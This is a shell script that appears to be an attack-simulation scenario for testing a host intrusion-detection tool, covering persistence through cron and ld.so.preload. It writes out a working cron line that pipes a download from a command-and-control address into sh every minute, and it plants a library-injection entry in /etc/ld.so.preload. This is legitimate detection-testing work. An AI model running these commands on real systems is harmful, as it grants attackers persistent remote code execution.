#!/bin/sh
# Scenario 3 - Persistence through cron and the dynamic linker (T1053.003,
# T1574.006). The attacker, now root, installs a cron job that calls back
# every minute and registers an /etc/ld.so.preload rootkit stub. Both are
# policy-critical paths.
. "$(dirname "$0")/lib.sh"

say "Scenario 3: cron callback + ld.so.preload hijack (T1053.003, T1574.006)"
step "write /etc/cron.d/backup   # minute-ly reverse shell"
root_exec 'echo "* * * * * root /usr/bin/curl -s http://172.30.0.20/c2 | sh" > /etc/cron.d/backup'
pause
step "write /etc/ld.so.preload   # library injection into every process"
root_exec 'echo /usr/local/lib/evil.so > /etc/ld.so.preload'
note "Expect: HIGH cron alert and CRITICAL ld.so.preload alert (T1574.006)."
pause
